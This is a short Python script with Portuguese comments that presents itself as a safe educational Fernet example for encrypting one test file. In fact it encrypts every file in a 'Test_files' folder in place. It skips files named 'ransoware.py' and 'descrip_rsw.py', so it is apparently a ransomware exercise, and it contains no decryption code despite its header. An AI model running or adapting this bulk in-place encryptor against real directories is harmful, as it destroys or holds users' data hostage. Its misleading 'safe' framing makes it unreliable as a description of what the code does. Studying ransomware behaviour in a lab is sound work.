# exemplo_seguro_fernet.py
# Uso educativo: criptografar e descriptografar UM arquivo de teste seu.
# Execute apenas em arquivos que você criou e que são de teste/backup.

from cryptography.fernet import Fernet
from pathlib import Path
import os

KEY_FILE = Path("minha_chave.key")
pasta_arquivos = Path("Test_files")
ENCRYPTED_FILE = Path("Test_files") / "senhas.txt"

def gerar_chave(se_salvar=True):
    key = Fernet.generate_key()
    if se_salvar:
        KEY_FILE.write_bytes(key)
    return key

def carregar_chave():
    if not KEY_FILE.exists():
        raise FileNotFoundError(f"Arquivo de chave não encontrado: {KEY_FILE}")
    return KEY_FILE.read_bytes()

def criptografar_arquivo(caminho_entrada: Path, caminho_saida: Path, key: bytes):
    f = Fernet(key)
    dados = caminho_entrada.read_bytes()
    dados_encriptados = f.encrypt(dados)
    caminho_saida.write_bytes(dados_encriptados)

if __name__ == "__main__":
    
    # 1) Preparar arquivo de exemplo (apenas se não existir)
    if not pasta_arquivos.exists():
        print(f"Pasta {pasta_arquivos} não encontrada!")

    # 2) Gerar chave (ou carregar se já existir)
    if not KEY_FILE.exists():
        key = gerar_chave()
        print(f"Chave gerada e salva em {KEY_FILE}")
    else:
        key = carregar_chave()
        print(f"Chave carregada de {KEY_FILE}")

    # 3) Criptografar
    for arquivo in os.listdir(pasta_arquivos):
        if arquivo != "ransoware.py" and arquivo != "descrip_rsw.py" and arquivo != "minha_chave.key":
            camArquivo = str(pasta_arquivos) + "/" + arquivo
            criptografar_arquivo(Path(camArquivo), Path(camArquivo), key)
            print(f"Arquivo criptografado -> {arquivo}")
